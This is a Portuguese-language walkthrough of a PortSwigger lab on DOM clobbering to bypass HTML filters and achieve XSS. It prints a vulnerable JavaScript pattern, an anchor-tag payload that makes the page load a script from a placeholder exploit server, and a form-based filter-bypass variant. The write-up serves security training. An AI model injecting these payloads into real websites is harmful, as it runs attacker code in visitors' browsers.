# Lab 07 — DOM Clobbering para Bypass de Filtros HTML

**Nível:** Expert
**URL:** https://portswigger.net/web-security/dom-based/dom-clobbering/lab-dom-clobbering-to-enable-xss
**Categoria:** DOM-based

## Objetivo

Usar DOM clobbering para sobrescrever variável JavaScript e carregar script malicioso, bypassando filtros de sanitização HTML.

## Vulnerabilidade

DOM clobbering permite que elementos HTML sobrescrevam propriedades globais JavaScript. O padrão vulnerável comum na aplicação:

```javascript
// Código vulnerável
var someObject = window.someObject || {};
var script = document.createElement('script');
script.src = someObject.url;         // se someObject.url for clobbered → RCE
document.body.appendChild(script);
```

O filtro HTML bloqueia `<script>` e eventos inline (`onerror`, `onload`), mas permite elementos `<a>` com `id` e `href`.

## Passos para resolver

1. Identificar o padrão vulnerável `window.someObject || {}` no código JavaScript da página
2. Confirmar que o campo de comentário/input aceita HTML e renderiza elementos com `id`
3. Injetar o payload de clobbering no campo que permite HTML
4. Recarregar a página — o script do servidor do atacante é carregado e executado

## Exploit / Payload

**Payload de DOM clobbering (injetar em campo que aceita HTML):**

```html
<!-- Injete este HTML num campo que aceita HTML (ex: comentário) -->
<!-- Dois elementos com mesmo ID criam uma coleção HTML -->
<a id=someObject><a id=someObject name=url href=//SEU-EXPLOIT-SERVER.exploit-server.net/malicious.js>
```

**Como funciona a coleção:**
```javascript
// Após injeção:
window.someObject          // → HTMLCollection com os dois <a>
window.someObject.url      // → href do elemento com name=url
                           // → "//SEU-EXPLOIT-SERVER.exploit-server.net/malicious.js"
```

**Variante com form para bypass de filtro de atributos:**

```html
<!-- Clobbering de propriedade 'attributes' para bypass de filtros -->
<form onclick=alert(1)><input id=attributes>Clique aqui
```

## Por que funciona

O DOM clobbering explora a peculiaridade do navegador que expõe elementos HTML com `id` como propriedades globais do objeto `window`. Quando dois elementos têm o mesmo `id`, o navegador cria uma `HTMLCollection`. O segundo elemento com `name=url` faz com que acessar `coleção.url` retorne o elemento com esse `name`, e acessar `.href` desse elemento retorna a URL do atributo `href`. O código JavaScript vulnerável usa `window.someObject || {}` — se `someObject` não estiver definido como variável JS, o navegador retorna o elemento DOM com aquele id. O resultado é que `someObject.url` aponta para o servidor do atacante, e o script malicioso é carregado e executado. O filtro HTML permite `<a>` com `id` e `href` mas bloqueia `<script>`, então a proteção é contornada sem usar tags de script.
